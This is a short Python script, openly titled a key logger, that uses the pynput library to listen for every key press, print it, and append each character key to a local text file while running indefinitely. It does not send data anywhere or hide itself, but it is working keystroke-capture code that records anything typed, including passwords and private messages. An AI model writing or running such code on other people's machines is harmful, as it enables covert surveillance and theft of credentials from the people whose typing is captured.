#Key logger not end on Enter key

from pynput import keyboard

def keyPressed(key):
    print(str(key))
    with open("keyfileEnter.txt", 'a') as logKey:
        try:
            logKey.write(key.char)
        except:
            pass   # ignores special keys like Enter

if __name__ == "__main__":
    listener = keyboard.Listener(on_press=keyPressed)
    listener.start()
    listener.join()   # keeps program running
